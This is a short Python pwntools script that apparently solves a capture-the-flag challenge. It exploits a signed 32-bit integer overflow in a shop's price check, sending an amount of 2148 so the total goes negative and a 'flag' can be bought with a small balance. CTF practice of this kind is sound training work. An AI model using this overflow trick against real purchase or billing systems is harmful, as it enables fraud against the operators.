#!/usr/bin/env python3
import sys
from pwn import *

def main():
    ip = sys.argv[1]
    port = int(sys.argv[2])

    # Integer overflow exploit:
    # price = 999999, we need amount > 0 such that (999999 * amount)
    # overflows signed 32-bit int to a negative value (which is <= your_money=10).
    # 999999 * 2148 = 2147997852 > 2^31-1 = 2147483647
    # Interpreted as signed int32: 2147997852 - 2^32 = -2146969444 (negative)
    # So total_price becomes negative, and 10 >= negative is true.
    amount = 2148

    r = remote(ip, port)

    # Wait for menu
    r.recvuntil(b"Input your choice:")

    # Select option 1: Purchase Flag
    r.sendline(b"1")

    # Wait for amount prompt
    r.recvuntil(b"Input the amount:")

    # Send the overflow-triggering amount
    r.sendline(str(amount).encode())

    # Receive the response which should contain the flag
    response = r.recvall(timeout=5).decode()
    print(response)

    r.close()

if __name__ == "__main__":
    main()
